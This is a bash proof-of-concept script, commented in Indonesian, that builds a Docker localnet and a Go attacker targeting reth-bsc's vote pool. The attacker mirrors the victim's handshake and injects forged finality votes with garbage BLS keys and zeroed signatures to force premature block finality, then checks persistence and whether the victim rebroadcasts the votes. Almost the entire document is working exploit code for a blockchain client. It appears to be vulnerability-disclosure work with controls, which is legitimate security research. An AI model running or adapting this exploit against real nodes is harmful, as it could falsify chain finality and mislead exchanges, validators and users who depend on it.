#!/usr/bin/env bash
# ============================================================================
# poc.sh — ONE-SHOT PoC: Premature Finality via Unverified P2P Vote Injection
# Target  : reth-bsc (vote_pool.rs RC-1 + RC-2)
# Jalanan : LOCALNET terisolasi (bsc-localnet sebagai miner, tanpa internet)
# Build   : Dockerfile RESMI reth-bsc (ENTRYPOINT reth-bsc) — atau RETH_BIN
# Artefak : poc-attack/audit-out/
# Usage   : ./poc.sh          (jalankan penuh)
#           ./poc.sh clean    (teardown semua)
# Override: RETH_SRC, RETH_BIN, RETH_FEATURES, RETH_BASE_IMG, GENESIS_JSON,
#           MINER_RPC, MINER_ENODE, NET_NAME, QUORUM, VICTIM_HOST_PORT, LOCALNET_DIR
# ============================================================================
set -uo pipefail

WORKDIR="$PWD/poc-attack"
OUT="$WORKDIR/audit-out"
ATTACK_IMAGE=bsc-attacker-poc
VICTIM_IMAGE=reth-bsc-poc
VICTIM_CTR=reth-victim
ATTACK_CTR=bsc-attacker
VICTIM_HOST_PORT="${VICTIM_HOST_PORT:-8548}"
VICTIM_RPC_HOST="http://127.0.0.1:$VICTIM_HOST_PORT"
LOCALNET_DIR="${LOCALNET_DIR:-$WORKDIR/bsc-localnet}"

if docker compose version >/dev/null 2>&1; then DC="docker compose"; else DC="docker-compose"; fi

jnum() { # $1=url $2=tag -> block number int (atau -1)
  curl -s -m 3 -X POST -H 'Content-Type: application/json' \
    --data "{\"jsonrpc\":\"2.0\",\"method\":\"eth_getBlockByNumber\",\"params\":[\"$2\",false],\"id\":1}" \
    "$1" | python3 -c "
import sys,json
try:
    r=json.load(sys.stdin).get('result')
    print(int(r['number'],16) if r else -1)
except Exception:
    print(-1)" 2>/dev/null || echo -1
}
rpc_raw() { curl -s -m 3 -X POST -H 'Content-Type: application/json' --data "$1" "$2"; }

# ---------------------------------------------------------------- clean
if [ "${1:-}" = "clean" ]; then
  docker rm -f "$VICTIM_CTR" "$ATTACK_CTR" 2>/dev/null
  docker volume rm poc-victim-data 2>/dev/null
  [ -d "$LOCALNET_DIR" ] && (cd "$LOCALNET_DIR" && $DC down -v >/dev/null 2>&1)
  docker rmi "$ATTACK_IMAGE" "$VICTIM_IMAGE" 2>/dev/null
  echo "[clean] selesai."; exit 0
fi

# ---------------------------------------------------------------- [0/9] prereq
for bin in docker git curl python3; do
  command -v $bin >/dev/null || { echo "FATAL: butuh $bin"; exit 1; }
done
RETH_SRC="${RETH_SRC:-}"
if [ -z "$RETH_SRC" ]; then
  for c in ../reth-bsc ./reth-bsc "$PWD/../reth-bsc"; do
    [ -f "$c/Cargo.toml" ] && [ -d "$c/src" ] && [ -f "$c/Dockerfile" ] && RETH_SRC="$c" && break
  done
fi
[ -n "$RETH_SRC" ] && [ -f "$RETH_SRC/Cargo.toml" ] || { echo "FATAL: source reth-bsc tidak ditemukan. Set RETH_SRC=/path/reth-bsc"; exit 1; }
RETH_SRC=$(cd "$RETH_SRC" && pwd)
echo "[0/9] Prereq OK. reth-bsc: $RETH_SRC"

mkdir -p "$WORKDIR/attacker" "$OUT"

# ---------------------------------------------------------------- [1/9] tulis file attacker
cat > "$WORKDIR/attacker/go.mod" <<'EOF'
module bscreth-poc-attacker

go 1.21

require github.com/ethereum/go-ethereum v1.13.5
EOF

cat > "$WORKDIR/attacker/Dockerfile" <<'EOF'
FROM golang:1.21-alpine AS build
ENV GOFLAGS=-mod=mod
WORKDIR /src
COPY go.mod ./
RUN go mod download
COPY main.go .
RUN CGO_ENABLED=0 go build -o /attacker .
FROM alpine:3.19
COPY --from=build /attacker /attacker
ENTRYPOINT ["/attacker"]
EOF

cat > "$WORKDIR/attacker/main.go" <<'EOF'
// PoC: Premature Finality via Unverified P2P Vote Injection (reth-bsc)
// Victim memanggil DIAL ke attacker (admin_addPeer) -> attacker = responder
// -> forkid-echo self-consistent by construction.
// Fase: OBSERVE -> CONTROL -> ATTACK -> PERSIST -> FORENSIC.
package main

import (
    "crypto/ecdsa"
    "crypto/rand"
    "encoding/hex"
    "encoding/json"
    "fmt"
    "math/big"
    "net/http"
    "os"
    "strconv"
    "strings"
    "sync"
    "time"

    "github.com/ethereum/go-ethereum/common"
    "github.com/ethereum/go-ethereum/crypto"
    "github.com/ethereum/go-ethereum/eth/forkid"
    "github.com/ethereum/go-ethereum/log"
    "github.com/ethereum/go-ethereum/p2p"
)

// ===== Wire types — field order = RLP field order (vote.rs; dikunci proto.rs reference vector) =====
type VoteData struct {
    SourceNumber uint64
    SourceHash   common.Hash
    TargetNumber uint64
    TargetHash   common.Hash
}
type VoteEnvelope struct {
    VoteAddress [48]byte // garbage — tidak pernah di-parse sebagai BLS point (RC-1)
    Signature   [96]byte // NOL — tidak pernah diverifikasi (RC-1)
    Data        VoteData
}
type votesPacket struct{ Votes []*VoteEnvelope } // RLP [[env...]] — wrapper 2 level
type capPacket struct {                          // RLP [version, extra] — paritas go-bsc
    ProtocolVersion uint64
    Extra           []byte
}
type ethStatus struct { // eth/68 status
    ProtocolVersion uint32
    NetworkID       uint64
    TD              *big.Int
    Head            common.Hash
    Genesis         common.Hash
    ForkID          forkid.ID
}

func env(k, d string) string {
    if v := os.Getenv(k); v != "" {
        return v
    }
    return d
}
func envInt(k string, d int) int {
    if v := os.Getenv(k); v != "" {
        if n, err := strconv.Atoi(v); err == nil {
            return n
        }
    }
    return d
}

type blk struct {
    Number string `json:"number"`
    Hash   string `json:"hash"`
}

func (b *blk) num() int64 {
    if b == nil || b.Number == "" {
        return -1
    }
    n := new(big.Int)
    n.SetString(strings.TrimPrefix(b.Number, "0x"), 16)
    return n.Int64()
}

func rpcBlock(url, tag string) *blk {
    body, _ := json.Marshal(map[string]any{
        "jsonrpc": "2.0", "id": 1, "method": "eth_getBlockByNumber", "params": []any{tag, false},
    })
    resp, err := http.Post(url, "application/json", strings.NewReader(string(body)))
    if err != nil {
        return nil
    }
    defer resp.Body.Close()
    var out struct {
        Result *blk `json:"result"`
    }
    if json.NewDecoder(resp.Body).Decode(&out) != nil {
        return nil
    }
    return out.Result
}

func rpcCall(url, method string, params []any) (json.RawMessage, error) {
    body, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": method, "params": params})
    resp, err := http.Post(url, "application/json", strings.NewReader(string(body)))
    if err != nil {
        return nil, err
    }
    defer resp.Body.Close()
    var out struct {
        Result json.RawMessage `json:"result"`
    }
    if err := json.NewDecoder(resp.Body).Decode(&out); err != nil {
        return nil, err
    }
    return out.Result, nil
}

// ================= injector =================
type injector struct {
    mu            sync.Mutex
    rw            p2p.MsgReadWriter
    cancel        chan struct{}
    forgedAttack  map[[48]byte]bool
    forgedControl map[[48]byte]bool
    lastSyncSeen  int
    lastSyncHit   int
    armed         bool
    rpc, enode    string
}

func (inj *injector) isArmed() bool {
    inj.mu.Lock()
    defer inj.mu.Unlock()
    return inj.armed
}

// eth/68 responder — mirror status victim (forkid self-consistent by construction)
func (inj *injector) runEth(peer *p2p.Peer, rw p2p.MsgReadWriter) error {
    msg, err := rw.ReadMsg()
    if err != nil {
        return err
    }
    if msg.Code != 0x00 {
        msg.Discard()
        return fmt.Errorf("expected eth status, got %d", msg.Code)
    }
    var theirs ethStatus
    if err := msg.Decode(&theirs); err != nil {
        return err
    }
    ours := theirs
    ours.ProtocolVersion = 68
    if err := p2p.Send(rw, 0x00, &ours); err != nil {
        return err
    }
    log.Info("eth/68 status MIRRORED", "network", theirs.NetworkID)
    for { // drain announcements
        msg, err := rw.ReadMsg()
        if err != nil {
            return err
        }
        msg.Discard()
    }
}

// bsc/2: baca capability victim -> kirim capability -> baca sync-dump -> ARMED
func (inj *injector) run(peer *p2p.Peer, rw p2p.MsgReadWriter) error {
    cancel := make(chan struct{})
    inj.mu.Lock()
    inj.cancel = cancel
    inj.mu.Unlock()
    crw := &cancelRW{rw: rw, cancel: cancel}

    msg, err := crw.ReadMsg()
    if err != nil {
        return err
    }
    if msg.Code != 0x00 {
        msg.Discard()
        return fmt.Errorf("expected bsc capability, got %d", msg.Code)
    }
    msg.Discard()
    // stream.rs: version EXACT 2; extra raw [0x00]
    if err := p2p.Send(crw, 0x00, &capPacket{ProtocolVersion: 2, Extra: []byte{0x00}}); err != nil {
        return err
    }
    log.Warn("bsc/2 handshake ESTABLISHED — NOL autentikasi", "peer", peer.ID().TerminalString())

    // register_peer() -> sync_pending_votes_to_peer(): dump pool dikirim ke session baru
    if msg, err := crw.ReadMsg(); err == nil {
        if msg.Code == 0x01 {
            var pkt votesPacket
            if derr := msg.Decode(&pkt); derr == nil {
                inj.mu.Lock()
                inj.lastSyncSeen = len(pkt.Votes)
                hit := 0
                for _, v := range pkt.Votes {
                    if inj.forgedAttack[v.VoteAddress] || inj.forgedControl[v.VoteAddress] {
                        hit++
                    }
                }
                inj.lastSyncHit = hit
                inj.mu.Unlock()
                log.Info("sync-dump diterima dari victim", "votes", len(pkt.Votes), "attacker_hits", hit)
            }
        } else {
            msg.Discard()
        }
    }

    inj.mu.Lock()
    inj.rw = rw
    inj.armed = true
    inj.mu.Unlock()

    for {
        msg, err := crw.ReadMsg()
        if err != nil {
            inj.mu.Lock()
            inj.rw, inj.armed = nil, false
            inj.mu.Unlock()
            return err
        }
        msg.Discard() // broadcast vote victim — drain
    }
}

type cancelRW struct {
    rw     p2p.MsgReadWriter
    cancel <-chan struct{}
}

func (c *cancelRW) ReadMsg() (p2p.Msg, error) {
    type res struct {
        m p2p.Msg
        e error
    }
    ch := make(chan res, 1)
    go func() { m, e := c.rw.ReadMsg(); ch <- res{m, e} }()
    select {
    case r := <-ch:
        return r.m, r.e
    case <-c.cancel:
        return p2p.Msg{}, fmt.Errorf("cancelled for forensic reconnect")
    }
}
func (c *cancelRW) WriteMsg(m p2p.Msg) error { return c.rw.WriteMsg(m) }

// SATU envelope per packet — handle_votes_broadcast() hanya meng-ingest elemen pertama.
func (inj *injector) send(v *VoteEnvelope) error {
    inj.mu.Lock()
    rw := inj.rw
    inj.mu.Unlock()
    if rw == nil {
        return fmt.Errorf("no bsc session")
    }
    return p2p.Send(rw, 0x01, &votesPacket{Votes: []*VoteEnvelope{v}})
}

func ensureArmed(rpc, enode string, inj *injector, timeout time.Duration) bool {
    deadline := time.Now().Add(timeout)
    for time.Now().Before(deadline) {
        if inj.isArmed() {
            return true
        }
        _, _ = rpcCall(rpc, "admin_addPeer", []any{enode})
        time.Sleep(700 * time.Millisecond)
    }
    return inj.isArmed()
}

type headObs struct{ headNum, finNum int64 }

func watchHeads(rpc string, count int, inject bool, quorum int, wrongTarget bool, inj *injector, tag string) (obs []headObs, forged, late int) {
    var lastHash string
    for len(obs) < count {
        head := rpcBlock(rpc, "latest")
        if head == nil || head.Hash == lastHash || head.num() < 2 {
            time.Sleep(200 * time.Millisecond)
            continue
        }
        lastHash = head.Hash
        n := head.num()
        before := int64(-1)
        if b := rpcBlock(rpc, "finalized"); b != nil {
            before = b.num()
        }

        if inject {
            if !inj.isArmed() { // watchdog re-arm
                _, _ = rpcCall(inj.rpc, "admin_addPeer", []any{inj.enode})
                time.Sleep(1200 * time.Millisecond)
            }
            target := common.HexToHash(head.Hash) // dibaca LIVE dari state victim
            var book map[[48]byte]bool
            if wrongTarget { // kontrol negatif: bucket yang tak pernah dibaca
                book = inj.forgedControl
                var junk [32]byte
                for i := range junk {
                    junk[i] = byte(int(n)*7 + i)
                }
                target = common.Hash(junk)
            } else {
                book = inj.forgedAttack
            }
            for i := 0; i < quorum; i++ {
                var addr [48]byte
                rand.Read(addr[:]) // BLS pubkey garbage
                book[addr] = true
                if err := inj.send(&VoteEnvelope{
                    VoteAddress: addr,
                    Signature:   [96]byte{}, // NOL
                    Data: VoteData{
                        SourceNumber: uint64(n - 1), // steady state: justified == head-1
                        SourceHash:   common.Hash{}, // filter TIDAK memeriksa source_hash (RC-2)
                        TargetNumber: uint64(n),
                        TargetHash:   target,
                    },
                }); err != nil {
                    log.Warn("inject failed", "phase", tag, "err", err)
                    break
                }
            }
        }

        // Window: sampai head baru ATAU finality melompat ATAU timeout.
        // Premature = finalized mencapai n-1 SELAGU head masih n
        // (organik BEP-126: finalized = head-2; n-1 baru organik setelah blok n+1 mendarat).
        after := before
        forgedThis, lateThis := false, false
        deadline := time.Now().Add(8 * time.Second)
        for time.Now().Before(deadline) {
            time.Sleep(120 * time.Millisecond)
            cur := rpcBlock(rpc, "latest")
            f := int64(-1)
            if b := rpcBlock(rpc, "finalized"); b != nil {
                f = b.num()
            }
            if inject && f == n-1 && before < n-1 {
                if cur != nil && cur.Hash == head.Hash {
                    forgedThis = true // PREMATURE — sebelum blok berikutnya
                } else {
                    lateThis = true // tercapai tapi setelah head bergerak = organik
                }
                after = f
                break
            }
            after = f
            if cur != nil && cur.Hash != head.Hash {
                break
            }
        }
        if forgedThis {
            forged++
        }
        if lateThis {
            late++
        }
        obs = append(obs, headObs{n, before})
        log.Info("window", "phase", tag, "head", n, "fin_before", before, "fin_after", after,
            "premature_forged", forgedThis, "late_or_organic", lateThis)
    }
    return
}

func main() {
    rpc := env("VICTIM_RPC", "http://reth-victim:8545")
    quorum := envInt("QUORUM", 21)
    advertise := env("ADVERTISE_IP", "bsc-attacker")
    port := envInt("LISTEN_PORT", 30303)
    observeHeads := envInt("OBSERVE_HEADS", 6)
    controlHeads := envInt("CONTROL_HEADS", 3)
    attackHeads := envInt("ATTACK_HEADS", 6)
    persistHeads := envInt("PERSIST_HEADS", 8)

    var key *ecdsa.PrivateKey
    if hk := os.Getenv("ATTACKER_KEY"); hk != "" {
        b, _ := hex.DecodeString(hk)
        key, _ = crypto.ToECDSA(b)
    } else {
        key, _ = crypto.GenerateKey()
    }
    pub := crypto.FromECDSAPub(&key.PublicKey)[1:]
    enode := fmt.Sprintf("enode://%s@%s:%d", hex.EncodeToString(pub), advertise, port)
    log.Warn("ATTACKER ENODE", "enode", enode)

    inj := &injector{
        forgedAttack:  map[[48]byte]bool{},
        forgedControl: map[[48]byte]bool{},
        rpc:           rpc,
        enode:         enode,
    }
    srv := &p2p.Server{Config: p2p.Config{
        PrivateKey: key, MaxPeers: 16, NoDiscovery: true,
        ListenAddr: fmt.Sprintf(":%d", port),
        Protocols: []p2p.Protocol{
            {Name: "eth", Version: 68, Length: 17, Run: inj.runEth},
            {Name: "bsc", Version: 2, Length: 4, Run: inj.run},
        },
    }}
    if err := srv.Start(); err != nil {
        panic(err)
    }
    defer srv.Stop()

    if !ensureArmed(rpc, enode, inj, 40*time.Second) {
        log.Crit("bsc/2 session tidak terbentuk — cek network docker / ADVERTISE_IP")
    }
    log.Warn("bsc/2 session ARMED", "quorum", quorum)

    log.Warn("=== FASE 1: OBSERVE (normal flow — LOGIC_GATE_4) ===")
    obs, _, _ := watchHeads(rpc, observeHeads, false, 0, false, inj, "observe")
    moved := false
    for i := 1; i < len(obs); i++ {
        if obs[i].finNum > obs[i-1].finNum {
            moved = true
        }
    }
    if moved {
        log.Warn("CHECKPOINT-1 OK — finality organik bergerak; window steady-state TERBUKA")
    } else {
        log.Warn("CHECKPOINT-1 GAGAL — finality organik tidak bergerak (validator localnet tidak vote?). Window steady-state mungkin tertutup; keterbatasan setup, BUKAN refute temuan (bukti engine: unit test in-tree + source).")
    }

    log.Warn("=== FASE 2: CONTROL (target_hash acak — harus no-op) ===")
    _, ctlForged, _ := watchHeads(rpc, controlHeads, true, quorum, true, inj, "control")
    if ctlForged == 0 {
        log.Warn("NEGATIVE CONTROL OK — vote target salah tidak mengubah finality")
    } else {
        log.Error("ANOMALI CONTROL — finality berubah tanpa target_hash valid")
    }

    log.Warn("=== FASE 3: ATTACK (quorum envelope garbage per head, 0 signature valid) ===")
    ensureArmed(rpc, enode, inj, 10*time.Second)
    _, atkForged, atkLate := watchHeads(rpc, attackHeads, true, quorum, false, inj, "attack")
    if atkForged > 0 {
        log.Error(">>> PREMATURE FINALITY FORGED <<<",
            "windows_forged", atkForged, "of", attackHeads,
            "votes_per_head", quorum, "valid_bls_signatures", 0)
    } else {
        log.Warn("TIDAK ada forge prematur teramati", "late_only", atkLate,
            "note", "window tertutup / CHECKPOINT-1 gagal")
    }

    log.Warn("=== FASE 4: PERSIST (injeksi DIHENTIKAN — poison dibaca ulang import-path?) ===")
    per, _, _ := watchHeads(rpc, persistHeads, false, 0, false, inj, "persist")
    vals := []int64{}
    for _, o := range per {
        vals = append(vals, o.finNum)
    }
    flap := false
    for i := 1; i < len(vals); i++ {
        if vals[i] < vals[i-1] {
            flap = true
        }
    }
    log.Warn("PERSIST RESULT", "finalized_sequence", vals, "flapping", flap,
        "note", "flapping = finality view inkonsisten antar-FCU (poison vs snapshot)")

    log.Warn("=== FASE 5: FORENSIC (drop session -> re-add -> baca sync-dump victim) ===")
    inj.mu.Lock()
    if inj.cancel != nil {
        close(inj.cancel)
    }
    inj.mu.Unlock()
    time.Sleep(2 * time.Second)
    found := false
    for i := 0; i < 40 && !found; i++ {
        _, _ = rpcCall(rpc, "admin_addPeer", []any{enode})
        time.Sleep(700 * time.Millisecond)
        inj.mu.Lock()
        seen, hit, armed := inj.lastSyncSeen, inj.lastSyncHit, inj.armed
        inj.mu.Unlock()
        if armed && seen > 0 {
            log.Error(">>> VICTIM RETRANSMISI ENVELOPE TAK-TERVERIFIKASI (BUKTI WIRE) <<<",
                "votes_disinkronkan", seen, "attacker_envelope_hits", hit,
                "note", "sync_pending_votes_to_peer menyiarkan ulang isi pool (termasuk vote sampah) ke peer baru")
            found = true
        }
    }
    if !found {
        log.Warn("forensic: sync-dump tidak diterima (pool kosong / reconnect gagal)")
    }

    if atkForged > 0 {
        os.Exit(0)
    }
    os.Exit(3)
}
EOF
echo "[1/9] File attacker tertulis: $WORKDIR/attacker"

# ---------------------------------------------------------------- [2/9] localnet miner up
if [ ! -d "$LOCALNET_DIR" ]; then
  git clone --depth 1 https://github.com/bnb-chain/bsc-localnet.git "$LOCALNET_DIR" || { echo "FATAL: clone bsc-localnet gagal"; exit 1; }
fi
echo "[2/9] Start miner (bsc-localnet compose) — generator membuat genesis + validator ber-vote-key..."
( cd "$LOCALNET_DIR" && $DC up -d --build ) || { echo "FATAL: compose up gagal"; exit 1; }

echo "    Menunggu validator memproduksi blok..."
MINER_RPC="${MINER_RPC:-}"
if [ -z "$MINER_RPC" ]; then
  CANDS=""
  for c in $(docker ps --format '{{.Names}}'); do
    case "$c" in *validat*|*bsc*|*localnet*) ;; *) continue ;; esac
    for pm in $(docker port "$c" 2>/dev/null | awk -F' -> ' '{print $2}' | grep -oE '[0-9]+$' | sort -u); do
      CANDS="$CANDS $pm"
    done
  done
  CANDS="$CANDS 8545 8546 8547 8548 8549 8550 8551"
  for p in $(printf '%s\n' $CANDS | sort -un); do
    if rpc_raw '{"jsonrpc":"2.0","method":"eth_blockNumber","params":[],"id":1}' "http://127.0.0.1:$p" 2>/dev/null | grep -q '"result"'; then
      MINER_RPC="http://127.0.0.1:$p"; break
    fi
  done
fi
[ -n "$MINER_RPC" ] || { echo "FATAL: RPC miner tidak ditemukan. Set MINER_RPC=http://127.0.0.1:<port> manual."; exit 1; }
echo "    MINER_RPC=$MINER_RPC"

VAL_CTR=$(docker ps --format '{{.Names}}' | grep -iE 'validat' | head -1)
[ -z "$VAL_CTR" ] && VAL_CTR=$(docker ps --format '{{.Names}}' | grep -iE 'bsc|localnet' | head -1)
[ -n "$VAL_CTR" ] || { echo "FATAL: container validator tidak ditemukan."; exit 1; }
echo "    validator container: $VAL_CTR"

# ---------------------------------------------------------------- [3/9] discovery: enode, network, genesis, quorum
if [ -z "${MINER_ENODE:-}" ]; then
  RAW=$(rpc_raw '{"jsonrpc":"2.0","method":"admin_nodeInfo","params":[],"id":1}' "$MINER_RPC" \
    | python3 -c "import sys,json;print(json.load(sys.stdin)['result']['enode'])" 2>/dev/null || true)
  [ -n "$RAW" ] || { echo "FATAL: admin_nodeInfo gagal di $MINER_RPC. Set MINER_ENODE manual (host diganti nama container validator)."; exit 1; }
  MINER_ENODE=$(python3 - "$RAW" "$VAL_CTR" <<'PY'
import re, sys
raw, host = sys.argv[1], sys.argv[2]
m = re.match(r'(enode://[0-9a-f]+)@[^:]+:(\d+)(.*)', raw)
print(f"{m.group(1)}@{host}:{m.group(2)}{m.group(3)}" if m else raw)
PY
)
fi
NET_NAME="${NET_NAME:-$(docker inspect -f '{{range $k,$_ := .NetworkSettings.Networks}}{{$k}}{{end}}' "$VAL_CTR")}"
[ -n "$NET_NAME" ] || { echo "FATAL: network docker tidak terdeteksi."; exit 1; }
echo "[3/9] NET=$NET_NAME  MINER_ENODE=${MINER_ENODE%%\?*}"

if [ -z "${GENESIS_JSON:-}" ]; then
  GENESIS_JSON=$(find "$LOCALNET_DIR" -maxdepth 5 -name 'genesis.json' 2>/dev/null | head -1 || true)
fi
[ -n "$GENESIS_JSON" ] && [ -f "$GENESIS_JSON" ] || { echo "FATAL: genesis.json tidak ditemukan di $LOCALNET_DIR. Set GENESIS_JSON=/path manual."; exit 1; }
echo "    GENESIS_JSON=$GENESIS_JSON"

if [ -z "${QUORUM:-}" ]; then
  N=$(( (cd "$LOCALNET_DIR" && $DC ps --services 2>/dev/null || true) | grep -ci validat || true ))
  [ "${N:-0}" -ge 1 ] 2>/dev/null || N=0
  if [ "$N" -ge 1 ]; then
    QUORUM=$(python3 -c "import math;print(math.ceil(2*$N/3))")
    echo "    validator=$N -> QUORUM=$QUORUM"
  else
    QUORUM=21; echo "    jumlah validator tak terdeteksi -> QUORUM=21 (overshoot aman untuk N<=31)"
  fi
fi

# ---------------------------------------------------------------- [4/9] build image attacker
echo "[4/9] Build image attacker..."
docker build -q -t "$ATTACK_IMAGE" "$WORKDIR/attacker" >/dev/null || { echo "FATAL: build attacker gagal"; exit 1; }

# ---------------------------------------------------------------- [5/9] build image victim
# Urutan preferensi:
#   (a) RETH_BIN eksplisit / auto-detect target/release/reth-bsc  -> wrapper image tipis
#   (b) Dockerfile RESMI repo (paritas build upstream; ENTRYPOINT reth-bsc)
#   (c) Fallback Dockerfile minimal (kalau frontend labs syntax tidak tersedia)
RETH_BIN="${RETH_BIN:-}"
if [ -z "$RETH_BIN" ] && [ -x "$RETH_SRC/target/release/reth-bsc" ]; then
  RETH_BIN="$RETH_SRC/target/release/reth-bsc"
fi

if [ -n "$RETH_BIN" ]; then
  echo "[5/9] Pakai binary prebuilt: $RETH_BIN (skip docker build 10-40 menit)"
  mkdir -p "$WORKDIR/binimg"
  cp "$RETH_BIN" "$WORKDIR/binimg/reth-bsc"
  cat > "$WORKDIR/binimg/Dockerfile" <<'EOF'
# Wrapper: binary prebuilt (hasil `make build`) — ENTRYPOINT sama dengan image resmi.
# Jika glibc mismatch (binary dibangun di distro lebih baru), set RETH_BASE_IMG sesuai distro build.
ARG RETH_BASE_IMG=ubuntu:22.04
FROM ${RETH_BASE_IMG}
COPY reth-bsc /usr/local/bin/reth-bsc
ENTRYPOINT ["/usr/local/bin/reth-bsc"]
EOF
  docker build -q -t "$VICTIM_IMAGE" --build-arg RETH_BASE_IMG="${RETH_BASE_IMG:-ubuntu:22.04}" "$WORKDIR/binimg" >/dev/null \
    || { echo "FATAL: wrapper image gagal — cek RETH_BASE_IMG vs distro build binary"; exit 1; }
else
  echo "[5/9] Build victim via Dockerfile RESMI reth-bsc (build pertama 10-40 menit)..."
  if docker build -q -t "$VICTIM_IMAGE" \
      --build-arg BUILD_PROFILE=release \
      --build-arg FEATURES="${RETH_FEATURES:-jemalloc,asm-keccak}" \
      "$RETH_SRC" >"$OUT/victim-build.log" 2>&1; then
    echo "    OK — image resmi (paritas make build)."
  else
    echo "    Dockerfile resmi gagal (frontend labs / build-arg?) — lihat $OUT/victim-build.log. Fallback Dockerfile minimal..."
    cat > "$WORKDIR/Dockerfile.reth" <<'EOF'
FROM lukemathwalker/cargo-chef:latest-rust-1 AS chef
WORKDIR /app
FROM chef AS planner
COPY . .
RUN cargo chef prepare --recipe-path recipe.json
FROM chef AS builder
COPY --from=planner /app/recipe.json recipe.json
RUN apt-get update && apt-get install -y libclang-dev pkg-config
RUN cargo chef cook --release --recipe-path recipe.json
COPY . .
RUN cargo build --release --bin reth-bsc
FROM ubuntu:22.04
COPY --from=builder /app/target/release/reth-bsc /usr/local/bin/reth-bsc
ENTRYPOINT ["/usr/local/bin/reth-bsc"]
EOF
    docker build -q -t "$VICTIM_IMAGE" -f "$WORKDIR/Dockerfile.reth" "$RETH_SRC" >"$OUT/victim-build-fallback.log" 2>&1 \
      || { echo "FATAL: kedua jalur build gagal — lihat audit-out/*.log"; exit 1; }
    echo "    OK — fallback image (tanpa features)."
  fi
fi

# ---------------------------------------------------------------- [6/9] victim up + sync checkpoint
# PERHATIAN: image resmi memakai ENTRYPOINT [reth-bsc] — jangan tulis 'reth-bsc' lagi di CMD.
echo "[6/9] Jalankan VICTIM (reth-bsc) di network localnet..."
docker rm -f "$VICTIM_CTR" >/dev/null 2>&1
docker volume rm poc-victim-data >/dev/null 2>&1
docker run -d --name "$VICTIM_CTR" --network "$NET_NAME" \
  -p "$VICTIM_HOST_PORT:8545" \
  -v "$GENESIS_JSON":/genesis.json:ro \
  -v poc-victim-data:/data \
  -e RUST_LOG="info,bsc_protocol=debug,bsc::vote=trace,bsc::block_import=debug,bsc::registry=debug" \
  "$VICTIM_IMAGE" node \
    --chain /genesis.json --datadir /data \
    --port 30303 --nat none \
    --http --http.addr 0.0.0.0 --http.port 8545 \
    --http.api eth,net,web3,admin \
    --trusted-peers "$MINER_ENODE" >/dev/null || { echo "FATAL: run victim gagal — cek: docker logs $VICTIM_CTR"; exit 1; }

echo "    CHECKPOINT: tunggu victim sinkron (polling)..."
V=0
for i in $(seq 1 240); do
  V=$(jnum "$VICTIM_RPC_HOST" latest)
  [ "$V" -ge 3 ] 2>/dev/null && break
  sleep 2
done
[ "$V" -ge 3 ] 2>/dev/null || { echo "FATAL: victim tidak sinkron (blok=$V). Log: docker logs $VICTIM_CTR"; exit 1; }
echo "    victim di blok $V"

# ---------------------------------------------------------------- [7/9] CHECKPOINT-1 + BEFORE
echo "[7/9] CHECKPOINT-1: verifikasi finality organik bergerak (normal flow)..."
F_PRE=$(jnum "$VICTIM_RPC_HOST" finalized)
sleep 20
F_POST=$(jnum "$VICTIM_RPC_HOST" finalized)
echo "{\"phase\":\"checkpoint1\",\"finalized_before\":$F_PRE,\"finalized_after\":$F_POST}" | tee "$OUT/checkpoint1.json"
if [ "$F_POST" -gt "$F_PRE" ] 2>/dev/null; then
  echo "    CHECKPOINT-1 OK (finalized $F_PRE -> $F_POST)"
else
  echo "    !! CHECKPOINT-1 GAGAL: finality organik tidak bergerak. Serangan steady-state kemungkinan tidak akan membuka window. Ini keterbatasan setup localnet — jalankan tetap untuk transkrip jujur."
fi

echo "    BEFORE snapshot:"
for i in 1 2 3; do
  rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC_HOST" | tee -a "$OUT/before-finalized.jsonl"; echo
  sleep 2
done

# ---------------------------------------------------------------- [8/9] ATTACKER
echo "[8/9] Jalankan ATTACKER (5 fase)..."
docker rm -f "$ATTACK_CTR" >/dev/null 2>&1
docker run --rm --name "$ATTACK_CTR" --network "$NET_NAME" \
  -e VICTIM_RPC="http://$VICTIM_CTR:8545" \
  -e ADVERTISE_IP="$ATTACK_CTR" -e LISTEN_PORT=30303 \
  -e QUORUM="$QUORUM" \
  -e OBSERVE_HEADS=6 -e CONTROL_HEADS=3 -e ATTACK_HEADS=6 -e PERSIST_HEADS=8 \
  "$ATTACK_IMAGE" 2>&1 | tee "$OUT/attack-transcript.log"
ARC=${PIPESTATUS[0]}

# ---------------------------------------------------------------- [9/9] AFTER + summary
echo "[9/9] AFTER snapshot:"
rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC_HOST" | tee "$OUT/after-finalized.jsonl"; echo
docker logs "$VICTIM_CTR" > "$OUT/victim.log" 2>&1

echo "===================================================================="
if [ "$ARC" = "0" ]; then
  echo "HASIL: PREMATURE FINALITY TERFORGE (exit attacker=0). Bukti: audit-out/attack-transcript.log (FASE 3 'PREMATURE FINALITY FORGED' + FASE 5 retransmisi)."
elif [ "$ARC" = "3" ]; then
  echo "HASIL: forge tidak teramati (exit=3). Cek: checkpoint1.json — jika FAIL, window tidak pernah terbuka (setup). Log victim: audit-out/victim.log (cari 'insert first vote into local pool')."
else
  echo "HASIL: attacker exit=$ARC (anomali) — baca transkrip."
fi
echo "Artefak : $OUT/"
echo "Teardown: ./poc.sh clean"
echo "===================================================================="
